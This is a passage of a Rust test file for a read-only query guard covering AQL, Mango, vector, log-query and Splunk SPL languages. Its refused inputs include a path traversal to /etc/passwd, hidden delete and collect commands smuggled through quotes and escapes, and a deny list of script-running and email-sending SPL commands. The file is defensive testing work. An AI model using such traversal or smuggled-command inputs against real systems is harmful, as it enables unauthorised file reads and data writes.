        "FOR u IN users RETURN 'unterminated",
        "FOR u IN `unterminated RETURN u",
        "FOR u IN users RETURN u\0",
        "FOR u IN users RETURN u\u{2028}",
        "FOR u IN üsers RETURN u",
        "FOR u IN users RETURN u;",
    ] {
        let verdict = aql(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

// ---------------------------------------------------------------------------
// Mango (CouchDB `_find`, DB-035): one strict JSON object with a selector and
// CouchDB's read options, plus an optional `database`.
// ---------------------------------------------------------------------------

fn mango(text: &str) -> gridpnt::guard::Verdict {
    classify_in(QueryLanguage::Mango, text)
}

#[test]
fn mango_finds_are_reads() {
    for text in [
        "{\"selector\": {}}",
        "{\"database\": \"people\", \"selector\": {\"age\": {\"$gt\": 30}}}",
        "{\"selector\": {\"name\": \"Ada\"}, \"fields\": [\"name\", \"age\"], \"limit\": 10, \"skip\": 5}",
        "{\"selector\": {\"$or\": [{\"a\": 1}, {\"b\": {\"$regex\": \"^x\"}}]}, \"sort\": [{\"name\": \"asc\"}, \"age\"]}",
        "{\"selector\": {}, \"use_index\": [\"ddoc\", \"idx\"], \"bookmark\": \"g1AAAA\", \"execution_stats\": true}",
        "{\"selector\": {}, \"conflicts\": false, \"stable\": true, \"update\": false, \"r\": 1, \"stale\": \"ok\"}",
        "  {\"selector\": {\"note\": \"DELETE everything\"}}  ",
    ] {
        let verdict = mango(text);
        assert!(verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn mango_refuses_anything_but_one_find() {
    for text in [
        "",
        "{}",
        "[]",
        "{\"selector\": {}} trailing",
        "{\"selector\": {}, \"selector\": {\"a\": 1}}",
        "{\"selector\": 1}",
        "{\"selector\": {}, \"limit\": -1}",
        "{\"selector\": {}, \"limit\": 1.5}",
        "{\"selector\": {}, \"fields\": [1]}",
        "{\"selector\": {}, \"docs\": [{\"_id\": \"x\"}]}",
        "{\"selector\": {}, \"_deleted\": true}",
        "{\"selector\": {}, \"database\": \"../_users\"}",
        "{\"selector\": {}, \"database\": \"\"}",
        "{\"selector\": {}, \"sort\": [{\"a\": \"sideways\"}]}",
        "{\"selector\": {}, \"stale\": \"maybe\"}",
        "{\"selector\": {}} // note",
    ] {
        let verdict = mango(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

// ---------------------------------------------------------------------------
// Vector databases (DB-037): one strict JSON object naming a collection and
// at most one of a vector to search near or ids to fetch; anything else is
// refused, so no write can be named.
// ---------------------------------------------------------------------------

fn vector(text: &str) -> gridpnt::guard::Verdict {
    classify_in(QueryLanguage::Vector, text)
}

#[test]
fn vector_reads_are_reads() {
    for text in [
        r#"{"collection": "docs"}"#,
        "{}",
        r#"  {"collection": "docs", "limit": 5, "fields": ["title", "year"], "include_vectors": true}  "#,
        r#"{"collection": "docs", "vector": [0.1, -0.2, 3e-2, 1], "limit": 3}"#,
        r#"{"vector": [1, 2]}"#,
        r#"{"collection": "docs", "ids": ["a", 2, "c"]}"#,
        r#"{"collection": "docs", "vector": [0.1], "filter": {"must": [{"key": "city", "match": {"value": "DELETE"}}]}}"#,
        r#"{"collection": "docs", "filter": "age > 10 and city == \"x\""}"#,
        r#"{"collection": "docs", "namespace": "eu", "using": "text", "vector": [0.5]}"#,
    ] {
        let verdict = vector(text);
        assert!(verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn vector_refuses_anything_but_one_read() {
    for text in [
        "",
        "[]",
        r#""docs""#,
        "SELECT * FROM docs",
        r#"{"collection": "docs", "upsert": [{"id": 1}]}"#,
        r#"{"collection": "docs", "delete": true}"#,
        r#"{"collection": "docs", "points": [{"id": 1, "vector": [1]}]}"#,
        r#"{"collection": "docs", "vector": [1], "ids": [1]}"#,
        r#"{"collection": "docs", "vector": []}"#,
        r#"{"collection": "docs", "vector": ["a"]}"#,
        r#"{"collection": "docs", "vector": [1, null]}"#,
        r#"{"collection": "docs", "ids": []}"#,
        r#"{"collection": "docs", "ids": [1.5]}"#,
        r#"{"collection": "docs", "ids": [{"x": 1}]}"#,
        r#"{"collection": "docs", "limit": -1}"#,
        r#"{"collection": "docs", "limit": 1.5}"#,
        r#"{"collection": "docs", "limit": "10"}"#,
        r#"{"collection": "docs", "fields": "title"}"#,
        r#"{"collection": "docs", "fields": [1]}"#,
        r#"{"collection": "docs", "include_vectors": "yes"}"#,
        r#"{"collection": "docs", "filter": 1}"#,
        r#"{"collection": "docs", "filter": [1]}"#,
        r#"{"collection": ""}"#,
        r#"{"collection": 5}"#,
        r#"{"collection": "docs", "namespace": 5}"#,
        r#"{"collection": "docs", "collection": "other"}"#,
        r#"{"collection": "docs"} {"collection": "other"}"#,
        r#"{"collection": "docs"} // note"#,
    ] {
        let verdict = vector(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

// ---------------------------------------------------------------------------
// Log queries (DB-044, DB-045). LogQL, LogsQL and the Logs Insights language
// cannot write, so their validators are structural and fail closed: one
// query, no control characters or Unicode line separators, balanced quotes
// and brackets, a start the language recognises, only the pipeline stages
// gridpnt knows, and nothing that is plainly another language. Each may
// open with `# range <duration>`; a CloudWatch query may also name its log
// groups on a `-- log groups: <name>, ...` line.
// ---------------------------------------------------------------------------

fn logql(text: &str) -> gridpnt::guard::Verdict {
    classify_in(QueryLanguage::LogQl, text)
}

#[test]
fn logql_log_and_metric_queries_are_reads() {
    for text in [
        "{app=\"api\"}",
        "{app=\"api\", env=~\"prod|staging\", pod!=\"x\", ns!~\"kube-.*\"}",
        "{app=\"api\"} |= \"error\"",
        "{app=\"api\"} |= \"error\" != \"timeout\" |~ \"5\\\\d\\\\d\" !~ `debug|trace`",
        "{app=\"api\"} |> \"<_> error <_>\" !> \"health\"",
        "{app=\"api\"} |= \"a\" or \"b\"",
        "{app=\"api\"} |= ip(\"10.0.0.0/8\")",
        "{app=\"api\"} | json",
        "{app=\"api\"} | json status=\"response.status\", path=\"request.path\"",
        "{app=\"api\"} | logfmt --strict --keep-empty",
        "{app=\"api\"} | logfmt level, msg=\"message\"",
        "{app=\"api\"} | regexp `(?P<ip>\\S+) (?P<method>\\w+)`",
        "{app=\"api\"} | pattern `<ip> - - <_> \"<method> <uri> <_>\" <status> <size>`",
        "{app=\"api\"} | unpack",
        "{app=\"api\"} | json | status >= 500 and duration > 1.5s or size < 10KB",
        "{app=\"api\"} | json | (level=\"error\" or level=\"warn\"), path!~\"/health.*\"",
        "{app=\"api\"} | json | __error__=\"\"",
        "{app=\"api\"} | line_format \"{{.level}}: {{.msg}}\"",
        "{app=\"api\"} | label_format lvl=level, msg=\"{{.message | ToUpper}}\"",
        "{app=\"api\"} | drop instance, pod=\"p1\" | keep app, level",
        "{app=\"api\"} | decolorize",
        "{app=\"api\"} | addr = ip(\"192.168.0.0/16\")",
        "{app=\"api\"} # a trailing note",
        "# a note\n{app=\"api\"}",
        "{app=\"api\"}\n  # between lines\n  |= \"x\"",
        "{service_name=\"ünïcödé\"} |= \"ошибка\"",
        "rate({app=\"api\"}[5m])",
        "count_over_time({app=\"api\"} |= \"error\" [5m])",
        "sum by (level) (count_over_time({app=\"api\"} | json [1m]))",
        "sum(rate({app=\"api\"}[5m])) without (pod)",
        "topk(5, sum by (path) (rate({app=\"api\"} | json [5m])))",
        "quantile_over_time(0.99, {app=\"api\"} | json | unwrap duration(latency) [5m]) by (path)",
        "sum_over_time({app=\"api\"} | logfmt | unwrap bytes(size) | __error__=\"\" [1h])",
        "sum(rate({app=\"a\"}[1m])) / sum(rate({app=\"b\"}[1m])) > 0.5",
        "sum(count_over_time({app=\"a\"}[1m] offset 1h))",
        "absent_over_time({app=\"api\"}[10m])",
        "vector(1)",
        "label_replace(rate({app=\"api\"}[1m]), \"dst\", \"$1\", \"app\", \"(.*)\")",
        "(sum(rate({app=\"a\"}[1m])))",
        "# range 1h\n{app=\"api\"}",
        "# range 6h step 5m\nsum(rate({app=\"api\"}[5m]))",
        "# RANGE 30m\ncount_over_time({app=\"x\"}[1m])",
        "\n  # range 2h\n\n{app=\"api\"}",
    ] {
        let verdict = logql(text);
        assert!(verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn logql_refuses_text_that_is_not_one_query() {
    for text in [
        "",
        "   ",
        "# only a comment",
        "# range 1h",
        "SELECT * FROM logs",
        "DELETE FROM logs",
        "up",
        "up{job=\"x\"}",
        "http_requests_total[5m]",
        "{app=\"api\"};",
        "{app=\"api\"}; {app=\"b\"}",
        "{app=\"api\"} {app=\"b\"}",
        "{}",
        "{app}",
        "{app=api}",
        "{app=\"api\",}",
        "{\"collection\": \"people\"}",
        "{app=\"api\" |= \"x\"}",
        "{app=\"api\"} | delete",
        "{app=\"api\"} | drop_all_logs",
        "{app=\"api\"} |",
        "{app=\"api\"} | json |",
        "{app=\"api\"} |=",
        "{app=\"api\"} |= error",
        "{app=\"api\"} | logfmt --force",
        "{app=\"api\"",
        "{app=\"api\"}}",
        "rate({app=\"api\"}[5m]",
        "rate({app=\"api\"}[5m)]",
        "{app=\"api} |= \"x\"",
        "{app=`api}",
        "{app=\"api\"} |= \"x\0\"",
        "{app=\"api\"} |= \"a\u{2028}\"",
        "{app=\"api\"}\u{000b}",
        "{app=\"api\"} \\ 2",
        "{app=\"api\"} | json $x",
        "{äpp=\"api\"}",
        "{app=\"api\"} |= \"x\" @ 1609746000",
        "{app=\"api\"} |= \"line\nbreak\"",
        "-- log groups: a\n{app=\"api\"}",
        "-- a note\n{app=\"api\"}",
        "# range banana\n{app=\"api\"}",
        "# range 0s\n{app=\"api\"}",
        "# range 1h step 1m\n{app=\"api\"}",
        "# range 1h\n# range 2h\n{app=\"api\"}",
        "-1 * sum(rate({app=\"a\"}[1m]))",
        "db.people.find({})",
        "people | take 10",
        "MATCH (n) RETURN n",
    ] {
        let verdict = logql(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

fn logsql(text: &str) -> gridpnt::guard::Verdict {
    classify_in(QueryLanguage::LogsQl, text)
}

#[test]
fn logsql_filters_and_pipes_are_reads() {
    for text in [
        "error",
        "*",
        "_time:5m error",
        "_time:5m AND error OR warning",
        "_time:1h -debug !info NOT trace",
        "\"connection refused\"",
        "'single quoted phrase'",
        "`backquoted phrase`",
        "\"say \\\"hi\\\"\"",
        "_stream:{app=\"nginx\"}",
        "{app=\"nginx\", env=~\"prod|staging\"}",
        "{app in (\"a\", \"b\")}",
        "_time:[2024-01-01Z, 2024-01-02Z)",
        "_time:[2024-01-01T00:00:00Z, 2024-01-01T01:00:00Z]",
        "_time:5m offset 1h",
        "_time:day_range[08:00, 18:00)",
        "level:error",
        "level:=\"error\"",
        "level:~\"err|warn\"",
        "status:>=500",
        "status:range(500, 599)",
        "size:>10KiB",
        "ip:ipv4_range(\"10.0.0.0/8\")",
        "user:in(\"alice\", \"bob\")",
        "user:in(_time:5m | fields user)",
        "host:i(\"WEB-1\")",
        "seq(\"connect\", \"refused\")",
        "_msg:contains_all(\"a\", \"b\")",
        "error (timeout OR refused)",
        "NOT(error)",
        "\"some phrase\"*",
        "* | stats count() as logs",
        "* | stats by (level) count() as n | sort by (n desc) | limit 10",
        "error | fields _time, host, _msg",
        "error | keep _time, _msg",
        "error | sort by (_time desc) | head 20",
        "error | uniq by (host) | top 5 by (host)",
        "error | extract \"ip=<ip> \" from _msg | filter ip:\"10.\"",
        "error | unpack_json | where status:>=500",
        "error | unpack_logfmt fields (level, msg)",
        "error | delete password, token",
        "error | rm secret | drop_empty_fields",
        "error | copy a as b | rename c as d | mv e as f | cp g as h",
        "error | format \"<host>: <_msg>\" as line",
        "error | math round(duration / 1000) as secs",
        "error | replace (\"password=\", \"***\") at _msg",
        "error | limit 10 | offset 5",
        "error | join by (user) (_time:1h login | fields user, ip)",
        "error | union (_time:1h warning)",
        "error | facets",
        "error | field_names",
        "error | stream_context before 5 after 5",
        "error | collapse_nums | decolorize",
        "error # a trailing note",
        "# a note\nerror",
        "_time:5m error\n# between\n| stats count()",
        "\"ошибка\"",
        "# range 1h\nerror",
        "# RANGE 2d\n* | stats count()",
    ] {
        let verdict = logsql(text);
        assert!(verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn logsql_refuses_text_that_is_not_one_query() {
    for text in [
        "",
        "   ",
        "# only a comment",
        "SELECT * FROM logs",
        "select count(*) from logs",
        "DELETE FROM logs",
        "WITH x AS (SELECT 1) SELECT * FROM x",
        "rate(http_requests_total[5m])",
        "db.people.find({})",
        "{\"collection\": \"people\"}",
        "_stream:{app=\"x\" | fields a}",
        "error;",
        "error; delete",
        "error | delete_all_logs",
        "error | tail",
        "error |",
        "error | | fields x",
        "| stats count()",
        "\"unterminated",
        "'unterminated",
        "`unterminated",
        "'it\\'s'",
        "\"line\nbreak\"",
        "error\0",
        "error\u{2028}",
        "error\u{000b}",
        "ошибка",
        "error \\ x",
        "(error",
        "error)",
        "_stream:{app=\"x\"",
        "-- log groups: a\nerror",
        "# range banana\nerror",
        "# range 1h step 1m\nerror",
        "people | take 10",
        "MATCH (n) RETURN n",
    ] {
        let verdict = logsql(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

fn logs_insights(text: &str) -> gridpnt::guard::Verdict {
    classify_in(QueryLanguage::LogsInsights, text)
}

#[test]
fn logs_insights_commands_are_reads() {
    for text in [
        "fields @timestamp, @message",
        "fields @timestamp, @message | sort @timestamp desc | limit 20",
        "fields @timestamp, @message\n| filter @message like /ERROR/\n| sort @timestamp desc\n| limit 20",
        "filter @message like /(?i)timeout|refused/ | stats count(*) by bin(5m)",
        "stats count(*) as n, avg(duration) by level | sort n desc",
        "fields bytes / 1024 as kb | filter kb > 10",
        "stats sum(bytes) / 1024 as kb",
        "parse @message \"user=* action=*\" as user, action | stats count() by action",
        "parse @message /(?<ip>\\d+\\.\\d+\\.\\d+\\.\\d+)/ | display ip",
        "filter @logStream = 'web-1' and status >= 500",
        "filter status in [500, 502, 503]",
        "filter not ispresent(error)",
        "filter @message =~ /a\\/b/",
        "dedup host | display host, @timestamp",
        "pattern @message",
        "diff",
        "unmask @message",
        "unnest items into item",
        "fields `my-field`, `@x.y`",
        "filterIndex requestId = 'abc' | fields @message",
        "where status = 500",
        "fields strlen(@message) as n | filter n > 100",
        "limit 10",
        "fields \"a|b\" as s",
        "filter @message like \"x|y\"",
        "FIELDS @message | SORT @timestamp DESC",
        "fields @timestamp # a trailing note",
        "# a note\nfields @message",
        "-- log groups: /aws/lambda/api\nfields @message",
        "-- log groups: /aws/lambda/api, /aws/lambda/jobs\n# range 6h\nstats count(*) by bin(1h)",
        "# range 1h\n-- log groups: app\nfields @message",
        "-- LOG GROUPS: app#1, my.group_2\nfields @message",
    ] {
        let verdict = logs_insights(text);
        assert!(verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn logs_insights_refuses_text_that_is_not_one_query() {
    let fifty_one: Vec<String> = (0..51).map(|i| format!("g{i}")).collect();
    let too_many = format!("-- log groups: {}\nfields @message", fifty_one.join(", "));
    for text in [
        "",
        "   ",
        "# only a comment",
        "-- log groups: app",
        "SELECT * FROM logs",
        "DELETE FROM logs",
        "SOURCE logGroups(namePrefix: ['/aws']) | fields @message",
        "fields @message | SOURCE logGroups(namePrefix: ['/aws'])",
        "fields @message | join other on id",
        "fields @message | lookup users id",
        "fields @message | estimate",
        "fields @message;",
        "fields @message |",
        "fields @message || sort x",
        "fields @message | | sort x",
        "| fields @message",
        "filter x in (fields y | filter z)",
        "\"unterminated",
        "fields 'unterminated",
        "fields `unterminated",
        "filter a = \"x\\\"y\"",
        "filter a = 'x\\'y'",
        "fields @message\0",
        "fields @message\u{2028}",
        "fields ünïcode",
        "fields @message { x }",
        "fields (a",
        "fields a)",
        "filter @message like /unterminated",
        "filter @message like /line\nbreak/",
        "-- log groups: bad name!\nfields @message",
        "-- log groups:\nfields @message",
        "-- log groups: a,,b\nfields @message",
        "-- log groups: a\n-- log groups: b\nfields @message",
        "-- a note\nfields @message",
        "# range 1h step 1m\nfields @message",
        too_many.as_str(),
        "people | take 10",
        "rate(x[5m])",
        "{app=\"x\"}",
        "MATCH (n) RETURN n",
    ] {
        let verdict = logs_insights(text);
        assert!(!verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

// ---------------------------------------------------------------------------
// SPL, Splunk's search language (DB-046). A query is a pipeline of commands,
// and some commands write (collect, outputlookup, delete ...) or act
// (sendemail, script, rest ...), so the validator is an allowlist: every
// command after a `|`, and the first command of every subsearch, must be
// one that only reads. At the top level, text before the first `|` is a
// search (gridpnt sends it to the `search` command), so a command's name
// there is only a word to search for. Quotes are read as Splunk reads them;
// a backtick (a macro or a comment), a backslash outside quotes, `;`,
// control characters, Unicode line separators and other non-ASCII text
// outside double quotes are refused, as are unbalanced quotes and brackets.
// A `# range` line may come first.
// ---------------------------------------------------------------------------

fn spl(text: &str) -> gridpnt::guard::Verdict {
    classify_in(QueryLanguage::Spl, text)
}

fn spl_refused(cases: &[&str]) {
    for text in cases {
        let verdict = spl(text);
        assert!(!verdict.allowed_read_only(), "{text:?} allowed: {verdict:?}");
    }
}

/// Every command gridpnt runs in SPL. Anything else is refused.
const SPL_COMMANDS: &[&str] = &[
    "search",
    "where",
    "eval",
    "fields",
    "table",
    "rename",
    "sort",
    "head",
    "tail",
    "dedup",
    "stats",
    "eventstats",
    "streamstats",
    "chart",
    "timechart",
    "top",
    "rare",
    "bin",
    "bucket",
    "rex",
    "regex",
    "spath",
    "fillnull",
    "makemv",
    "mvexpand",
    "nomv",
    "convert",
    "addtotals",
    "addcoltotals",
    "accum",
    "delta",
    "fieldformat",
    "transaction",
    "reverse",
    "uniq",
    "return",
    "format",
    "untable",
    "xyseries",
    "join",
    "append",
    "appendcols",
    "appendpipe",
    "union",
    "lookup",
    "inputlookup",
    "tstats",
    "metadata",
    "eventcount",
    "makeresults",
    "iplocation",
    "geostats",
    "predict",
    "anomalydetection",
    "cluster",
    "kmeans",
    "contingency",
    "correlate",
    "fieldsummary",
    "datamodel",
    "from",
    "multisearch",
    "set",
    "sistats",
    "sichart",
    "sitimechart",
    "sitop",
    "sirare",
    "mstats",
    "mcatalog",
];

#[test]
fn spl_reads_are_allowed() {
    for text in [
        // A search, with or without the word `search`.
        "index=main",
        "index=main error",
        "index=web sourcetype=access_combined status>=500 earliest=-24h latest=now",
        "error OR warning NOT debug",
        "\"connection refused\"",
        "index=\"web\" sourcetype=\"access_combined\"",
        "index=web (status=404 OR status=500) NOT uri=\"/health\"",
        "index=web status IN (404, 500)",
        "index=web TERM(10.0.0.1) CASE(Error)",
        "search index=main | head 10",
        "SEARCH index=main",
        "  index=web  ",
        "index=web #hashtag",
        // Before the first `|`, a command's name is only a word to search for.
        "index=web delete failed",
        "index=web collect OR outputlookup",
        "index=web | search collect",
        "index=web | eval action=\"delete\" | where outputlookup=1",
        "index=web | stats count by collect",
        "index=web | search savedsearch_name=nightly",
        // Commands that read.
        "index=main | stats count by host",
        "index=main | STATS count BY host",
        "index=web | where status >= 500 | table _time, host, status",
        "index=web | where status!=200 AND bytes<=1024",
        "index=web | where like(uri, \"%/api/%\")",
        "index=web | eval kb=bytes/1024, slow=if(duration>1, \"yes\", \"no\") | fields host, kb, slow",
        "index=web | eval {host}=bytes",
        "index=web | stats count(eval(status=\"500\")) as errors",
        "index=web | rename clientip AS ip | sort - count | head 20",
        "index=web | timechart span=1h count by status",
        "index=web | chart count over host by status",
        "index=web | top limit=5 uri | rare useragent",
        "index=web | bin _time span=5m | stats avg(bytes) as avg_bytes by _time",
        "index=web | bucket _time span=1d | stats count by _time",
        r#"index=web | rex field=_raw "user=(?<user>\w+)" | stats dc(user)"#,
        r#"index=web | regex _raw="^\d{3} [a-z]+""#,
        "index=web | rex mode=sed field=uri \"s/[0-9]+/N/g\"",
        "index=web | spath input=payload path=user.id output=uid",
        "index=web | fillnull value=0 bytes | makemv delim=\",\" tags | mvexpand tags | nomv tags",
        "index=web | convert ctime(_time) | addtotals | addcoltotals",
        "index=web | accum count | delta count as change | fieldformat count=tostring(count, \"commas\")",
        "index=web | transaction clientip maxspan=5m | reverse | uniq",
        "index=web | dedup host | tail 5",
        "index=web | eventstats avg(bytes) as avg | streamstats count",
        "index=web | iplocation clientip | geostats count by Country",
        "index=web | timechart count | predict count",
        "index=web | anomalydetection | cluster showcount=t | kmeans k=3 bytes",
        "index=web | contingency host status | correlate",
        "index=web | fieldsummary",
        "index=web | sistats count by host",
        "index=web | sichart count by host",
        "index=web | sitimechart count",
        "index=web | sitop host | sirare host",
        "index=web | untable _time name value | xyseries _time name value",
        "index=web | stats count by host | return 10 host",
        // Generating commands after a leading pipe.
        "| makeresults",
        "| makeresults count=5 | eval n=random()",
        "| tstats count where index=* by index, sourcetype",
        "| tstats summariesonly=t count from datamodel=Web.Web by Web.status",
        "| metadata type=sourcetypes index=main",
        "| eventcount summarize=false index=*",
        "| datamodel Web Web search",
        "| from datamodel:Web.Web",
        "| from datamodel:\"Web.Web\"",
        "| from datamodel Web.Web",
        "| from datamodel \"Web.Web\"",
        "| from lookup:users",
        "| from lookup geo_attr_countries.csv",
        "| mstats avg(cpu.pct) where index=metrics by host span=1m",
        "| mcatalog values(metric_name) where index=metrics",
        "| inputlookup users.csv",
        "| inputlookup max=10 users.csv where active=1",
        "| inputlookup strict=t start=0 users_kv",
        "| inputlookup users.csv where name=\"append=t\"",
        "index=web | lookup users uid OUTPUT name AS user_name",
        "index=web | lookup local=t update=true users uid OUTPUTNEW name",
        // Subsearches, each checked by the same rules.
        "index=web [search index=auth action=failure | fields clientip | format]",
        "index=web [search index=auth | return 5 clientip]",
        "[search index=auth | return clientip]",
        "index=web [| inputlookup bad_ips.csv | fields clientip]",
        "index=web [inputlookup bad_ips.csv | fields clientip]",
        "index=web | join type=left clientip [search index=geo | fields clientip, country]",
        "index=web | append [search index=app | head 5] | appendcols [search index=db | stats count]",
        "index=web | appendpipe [stats count by host]",
        "| union [search index=a] [search index=b]",
        "| union datamodel:Web [search index=a] maxout=100",
        "| union inputlookup:users [search index=a]",
        "| multisearch [search index=a] [search index=b]",
        "| set union [search index=a | fields host] [search index=b | fields host]",
        "index=web [search index=a [search index=b | fields host] | fields host]",
        // Quotes are read as Splunk reads them: a `|`, `[` or `]` inside
        // them is text, and a backslash escapes a double quote.
        "index=web \"a | collect index=x\"",
        "index=web \"[search x]\"",
        r#"index=web | eval msg="say \"hi\" | delete""#,
        r#"index=web "a \" | collect index=x""#,
        r#"index=web | eval path="C:\\Windows\\temp""#,
        "index=web | eval x='field name' + 1 | where 'other field'=\"v\"",
        "index=web | search \"it's fine\"",
        "index=web | eval x=''",
        "index=web \"ошибка\"",
        // Line breaks and tabs are spaces.
        "index=web\n| stats count\n| sort -count",
        "index=web\r\n| stats count",
        "index=web\t| stats count",
        // A time range line, removed before the search is sent.
        "# range 24h\nindex=web | stats count",
        "# RANGE 7d\n| tstats count where index=* by index",
        "\n  # range 2h\n\nindex=web",
        // `inputlookup append=t` adds a lookup's rows to the results: a read.
        "| inputlookup append=t users.csv",
        "| inputlookup APPEND=TRUE users.csv",
        "| inputlookup append = t users.csv",
        "| inputlookup append=f users.csv",
        "index=web | append [| inputlookup append=t users.csv]",
    ] {
        let verdict = spl(text);
        assert!(verdict.allowed_read_only(), "{text:?}: {verdict:?}");
    }
}

#[test]
fn spl_every_allowed_command_reads_and_every_other_command_is_refused() {
    for command in SPL_COMMANDS {
        // `from` names a dataset and `union` reads subsearches; the rest take a word.
        let argument = match *command {
            "from" => "datamodel:Web",
            "union" => "[search index=a]",
            _ => "x",
        };
        let upper = command.to_uppercase();
        for text in [
            format!("index=web | {command} {argument}"),
            format!("index=web | {upper} {argument}"),
            format!("| {command} {argument}"),
            format!("index=web [{command} {argument}]"),
        ] {
            let verdict = spl(&text);
            assert!(verdict.allowed_read_only(), "{text:?}: {verdict:?}");
        }
    }
    // Commands that write, act, run code or reach other searches, then
    // aliases and others not on the list, written every way Splunk reads a
    // command's name.
    for command in [
        "collect",
        "delete",
        "dump",
        "map",
        "mcollect",
        "meventcollect",
        "outputcsv",
        "outputlookup",
        "outputtext",
        "run",
        "runshellscript",
        "script",
        "sendalert",
        "sendemail",
        "tscollect",
        "fit",
        "apply",
        "savedsearch",
        "loadjob",
        "rest",
        "localop",
        "sendmsg",
        "summaryindex",
        "sumindex",
        "inputcsv",
        "transpose",
        "foreach",
        "history",
        "dbinspect",
        "input",
        "crawl",
        "pivot",
        "mycustomcommand",
        "stats2",
        "stat",
    ] {
        let upper = command.to_uppercase();
        let mixed: String = command
            .chars()
            .enumerate()
            .map(|(i, c)| if i % 2 == 0 { c.to_ascii_uppercase() } else { c })
            .collect();
        let cases = [
            format!("index=web | {command} index=summary"),
            format!("index=web | {upper} index=summary"),
            format!("index=web | {mixed}"),
            format!("index=web|{command}"),
            format!("index=web |{command}"),
            format!("index=web\n|\n{command} x"),
            format!("index=web |\t{command}"),
            format!("index=web | {command}\n"),
            format!("| {command}"),
            format!("|{upper} x"),
            format!("index=web | stats count | {command}"),
            format!("index=web [search index=x | {command} y]"),
            format!("index=web [{command} y]"),
            format!("index=web [| {command} y]"),
            format!("index=web | append [| {command} y]"),
            format!("index=web | appendpipe [{command}]"),
            format!("index=web [search index=x [search index=y | {command}]]"),
            format!("# range 1h\nindex=web | {command}"),
        ];
        let refs: Vec<&str> = cases.iter().map(String::as_str).collect();
        spl_refused(&refs);
    }
}

#[test]
fn spl_refuses_commands_hidden_in_quotes_comments_and_escapes() {
    spl_refused(&[
        // A string that closes, or never closes, hides nothing.
        "index=web \"a\" | collect index=x",
        "index=web \"unterminated | collect index=x",
        "index=web | eval x=\"a\" | delete",
        "index=web | eval x=\"a'b\" | collect index=x",
        // Two backslashes before a quote end a string for one reader and
        // not for another.
        r#"index=web "a \\" | collect index=x"#,
        r#"index=web "a\\\\" | delete"#,
        r#"index=web | eval x="\\" | delete"#,
        // A single-quoted field name holds no `|`, brackets, double quote,
        // backslash or line break, and must close.
        "index=web 'a | collect index=x'",
        "index=web | eval x='a | collect'",
        "index=web | eval x='a\"b' | collect index=x",
        "index=web it's | collect",
        "index=web | eval x='unterminated",
        "index=web | eval x='a\\'b'",
        "index=web | eval x='a[b'",
        "index=web | eval x='a]b'",
        "index=web | eval x='a\nb'",
        // A string never spans lines.
        "index=web \"line\nbreak\"",
        "index=web \"line\r\nbreak\" | stats count",
        // Backticks run macros and open comments, even inside quotes.
        "index=web ``` | collect index=x ```",
        "index=web ```a note``` | stats count",
        "index=web `my_macro`",
        "index=web | `cleanup`",
        "index=web \"`macro`\"",
        "index=web `comment(\"x | delete\")`",
        "index=web | eval x='`'",
        // A backslash outside quotes escapes a `|` for some readers.
        "index=web \\| collect index=x",
        "index=web a\\\"b | collect",
        "index=web \\",
        // `;` ends a statement in SPL2.
        "index=web; | delete",
        "index=web; index=other",
    ]);
}

#[test]
fn spl_refuses_unbalanced_or_unreadable_text() {
    let deep = format!("index=web {}{}", "[search x ".repeat(40), "]".repeat(40));
    spl_refused(&[
        "",
        "   ",
        "# range 1h",
        "\n\n",
        // Pipes with no command.
        "|",
        "| ",
        "index=web |",
        "index=web || stats count",
        "index=web | | stats count",
        "index=web |= \"x\"",
        // Subsearches must balance, hold a pipeline, and start with
        // `search` or a command gridpnt runs.
        "index=web [search x",
        "index=web search x]",
        "index=web []",
        "index=web [ ]",
        "index=web [|]",
        "index=web [index=x | head 1]",
        "index=web [error]",
        "index=web [\"quoted\"]",
        "index=web [[search x]]",
        deep.as_str(),
        // Control characters, line separators and non-ASCII text outside
        // double quotes.
        "index=web\0 | stats count",
        "index=web \"\0\"",
        "index=web\u{2028}| collect",
        "index=web\u{2029}",
        "index=web\u{0085}",
        "index=web\u{000b}| stats count",
        "index=web\u{00a0}| stats count",
        "index=web | \u{ff43}ollect",
        "index=web | stats\u{200b}count",
        "index=web \"a\u{2028}b\"",
        "ошибка",
        // Another language.
        "SELECT * FROM people",
        "select host from web",
        "DELETE FROM logs",
        "WITH x AS (SELECT 1) SELECT * FROM x",
        "MATCH (n) RETURN n",
        // Header lines.
        "# range 1h step 1m\nindex=web",
        "-- log groups: a\nindex=web",
        "-- a note\nindex=web",
        "# range banana\nindex=web",
        "# range 1h\n# range 2h\nindex=web",
    ]);
}

#[test]
fn spl_lookups_and_datasets_stay_read_only() {
    spl_refused(&[
        // outputlookup's options are refused on every lookup command, and
        // `append` on `lookup`, which has no such option.
        "index=web | lookup append=t users uid",
        "index=web | lookup createinapp=t users uid",
        "index=web | lookup users uid create_empty=t",
        "| inputlookup override_if_empty=f users.csv",
        "| inputlookup key_field=_key users_kv",
        "| inputlookup output_format=splunk_mv_csv users.csv",
        "| inputlookup allow_updates=t users_kv",
        "index=web | lookup create_context=user users uid",
        // A lookup is named plainly.
        "| inputlookup ../../../etc/passwd",
        "| inputlookup x/../users.csv",
        "| inputlookup /opt/splunk/etc/users.csv",
        "| inputlookup \"users.csv\"",
        "| inputlookup .hidden.csv",
        "| inputlookup",
        "index=web | lookup",
        "index=web | lookup \"users\" uid",
        // `from` and `union` read data models, lookups and subsearches, never a saved search.
        "| from savedsearch:nightly",
        "| from SavedSearch:\"nightly job\"",
        "| from savedsearch nightly",
        "| from SAVEDSEARCH \"nightly job\"",
        "| from \"datamodel:Web\"",
        "| from lookup:../x",
        "| from lookup ../x",
        "| from lookup \"users.csv\"",
        "| from datamodel",
        "| from datamodel:",
        "| from",
        "| from datamodel:Web extra",
        "| from report:nightly",
        "| from datamodel:Web | collect index=x",
        "| union savedsearch:nightly [search index=a]",
        "| union SAVEDSEARCH:nightly",
        "| union datamodel:Web [search index=a] extra",
